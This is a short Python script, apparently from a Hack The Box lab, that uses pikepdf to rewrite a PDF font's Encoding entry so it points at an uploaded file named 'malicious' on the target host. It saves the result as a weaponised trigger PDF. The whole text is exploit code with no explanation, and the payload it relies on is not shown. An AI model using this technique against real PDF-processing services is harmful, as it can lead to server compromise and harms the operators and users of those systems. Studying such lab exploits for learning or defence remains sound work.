import pikepdf
from pikepdf import Dictionary, Name

pdf = pikepdf.open('trigger.pdf')

font = pdf.Root.Pages.Kids[0].Resources.Font.F1
font.Encoding = Name("/var/www/research.bedside.htb/uploads/malicious")

pdf.save('triggerFinal.pdf')
